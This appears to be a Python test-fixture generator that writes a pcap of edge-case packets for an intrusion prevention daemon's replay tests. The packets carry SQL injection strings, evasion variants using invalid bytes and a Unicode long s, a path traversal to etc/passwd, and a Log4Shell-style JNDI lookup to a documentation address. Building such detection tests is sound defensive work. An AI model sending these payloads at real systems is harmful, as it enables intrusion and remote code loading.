"""Write ipsd/tests/edge.pcap, the odd packets that ipsd/tests/cli.rs replays.

    python -m tools.make_edge_pcap        (from IPS/, after changing a packet)

One case per source port, 40001 to 40012. Every address is reserved for
documentation (RFC 5737, RFC 3849).
"""
from __future__ import annotations

from pathlib import Path

OUT = Path(__file__).resolve().parents[1] / "ipsd" / "tests" / "edge.pcap"

CLIENT, SERVER = "192.0.2.9", "192.0.2.1"
CLIENT6, SERVER6 = "2001:db8::9", "2001:db8::1"
ATTACK = b"GET /?q=1 union select 1 HTTP/1.1\r\n\r\n"


def packets() -> list:
    from scapy.all import ICMP, IP, TCP, UDP, Ether, IPv6, IPv6ExtHdrFragment, Raw, fragment6

    v4 = IP(src=CLIENT, dst=SERVER)
    v6 = IPv6(src=CLIENT6, dst=SERVER6)

    def tcp(sport: int, dport: int = 80, flags: str = "PA"):
        return TCP(sport=sport, dport=dport, flags=flags)

    cases = [
        v4 / tcp(40001) / Raw(ATTACK),
        v4 / tcp(40002, flags="S") / Raw(ATTACK),               # a SYN: never blockable
        v4 / tcp(40003, flags="P") / Raw(ATTACK),               # no ACK: never blockable
        v4 / UDP(sport=40004, dport=80) / Raw(ATTACK),          # UDP: never blockable
        v6 / tcp(40005) / Raw(ATTACK),
        v4 / tcp(40006),                                        # no payload
        v4 / ICMP() / Raw(ATTACK),                              # neither TCP nor UDP
        v4 / tcp(40007, dport=8081) / Raw(ATTACK),              # no rule on this port
        v4 / tcp(40008) / Raw(b"GET /?q=1 uni\xffon sel\xc3ect 1 HTTP/1.1"),  # not UTF-8
        v4 / tcp(40009) / Raw("GET /?q=1 UNION ſELECT HTTP/1.1".encode()),    # a long s is an s
        v4 / tcp(40010) / Raw(b"GET /..%2f..%2fetc%2fpasswd?q=1+union+select HTTP/1.1"),
        v4 / tcp(40011, dport=389) / Raw(b"${jndi:ldap://203.0.113.5/a}"),
        # The first piece has the ports and the attack; the second has neither.
        *fragment6(v6 / IPv6ExtHdrFragment(id=1) / UDP(sport=40012, dport=80)
                   / Raw(ATTACK + b"x" * 1500), 1280),
    ]
    framed = [Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / p for p in cases]
    for i, p in enumerate(framed):
        p.time = 1798761600 + i
    return framed


def main() -> None:
    from scapy.all import wrpcap

    wrpcap(str(OUT), packets())
    print(f"wrote {OUT}")


if __name__ == "__main__":
    main()
